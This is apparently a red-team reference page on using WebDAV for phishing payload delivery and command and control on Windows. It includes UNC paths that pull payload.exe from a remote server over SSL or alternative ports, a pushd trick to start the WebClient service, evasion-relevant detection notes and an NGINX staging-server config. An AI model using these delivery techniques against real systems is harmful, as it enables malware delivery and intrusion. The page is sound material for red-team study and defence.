# WebDAV

- [Overview](#WebDAV-Overview)
- [Operation Security Warnings](#WebDAV-OperationSecurityWarnings)
- [Using SSL & Alternative Ports](#WebDAV-UsingSSL&AlternativePorts)
- [Why Don't My WebDAV Payloads Work Reliably?](#WebDAV-WhyDon'tMyWebDAVPayloadsWorkReliably?)
- [Setting up a WebDAV server with NGINX](#WebDAV-SettingupaWebDAVserverwithNGINX)
- [References](#WebDAV-References)

# Overview

Web Distributed Authoring and Versioning (WebDAV) is a set of extensions to the HTTP protocol that allow clients to perform various "authoring" tasks such as uploading and moving files on the server. WebDAV can potentially be useful for phishing payloads or command and control (C2) as many Windows binaries and functions tend to fall back to WebDAV when SMB communication with a host cannot be established.

For example the expand.exe binary can be used to copy files via WebDAV:

```
expand \\live.sysinternals.com\coreinfo.exe blah.exe
Microsoft (R) File Expansion Utility
Copyright (c) Microsoft Corporation. All rights reserved.

Copying \\live.sysinternals.com\coreinfo.exe to blah.exe.
\\live.sysinternals.com\coreinfo.exe: 892088 bytes copied.
```

# Operation Security Warnings

- WebDAV uses uncommon HTTP verbs like PROPFIND that normal browsers won't send.
- Windows uses an unusual user agent such as Microsoft-WebDAV-MiniRedir/10.0.18362 when making WebDAV requests.

# Using SSL & Alternative Ports

By default, Windows will attempt to reach any WebDAV URL via HTTP on port 80. However, this behaviour can be changed by adding specific directives to the URL as shown below:

```
\\server@SSL@443\folder\payload.exe
\\server@SSL@8080\folder\payload.exe
```

# Why Don't My WebDAV Payloads Work Reliably?

If you start experimenting and testing WebDAV you will quickly discover they seem "flaky" and don't work sometimes but work perfectly other times. The typical culprit for WebDAV payloads not working is that the WebClient service (responsible for handling WebDAV requests) is stopped by default on Windows. Once this service is started (e.g. by browsing to a WebDAV server using explorer), then WebDAV payloads work more reliably. However, getting the service started can be problematic depending on the specific payload used. One way to force the service to start is via browsing to the WebDAV server using the pushd command:

```
pushd \\server\folder & popd
```

# Setting up a WebDAV server with NGINX

NGINX has a optional modules to support WebDAV including [ngx\_http\_dav\_module](https://nginx.org/en/docs/http/ngx_http_dav_module.html) and [nginx-dav-ext-module](https://github.com/arut/nginx-dav-ext-module). These modules are not compiled in NGINX by default.

The easiest way to get NGINX setup with this module installed is to use the nginx-extras package available in Debian and Ubuntu distributions:

```
sudo apt-get remove nginx nginx-* -y
sudo apt-get update
sudo apt-get install nginx-extras
```

An example read only WebDAV configuration for NGINX is shown below:

```
server {
        listen 80 default_server;
        root /var/www/html;
        server_name _;

        dav_methods COPY;
        dav_ext_methods PROPFIND OPTIONS;

        location / {
                try_files $uri $uri/ =404;
        }
}
```

# References

- [dee3 - Red Team: Use Case of Open Source Weaponization](https://medium.com/@ditrizna/red-team-use-case-of-open-source-weaponization-5b22b0e287a5)
- [Arno0x - WebDavDelivery](https://github.com/Arno0x/WebDavDelivery)
- [TrustedSec - How to Set Up a Quick, Simple WebDAV Server for Remote File Sharing](https://www.trustedsec.com/blog/how-to-set-up-a-quick-simple-webdav-server-for-remote-file-sharing/)
- [Imre Rad - The trouble with Microsoft’s Troubleshooters](https://medium.com/@radimre83/the-trouble-with-microsofts-troubleshooters-6e32fc80b8bd)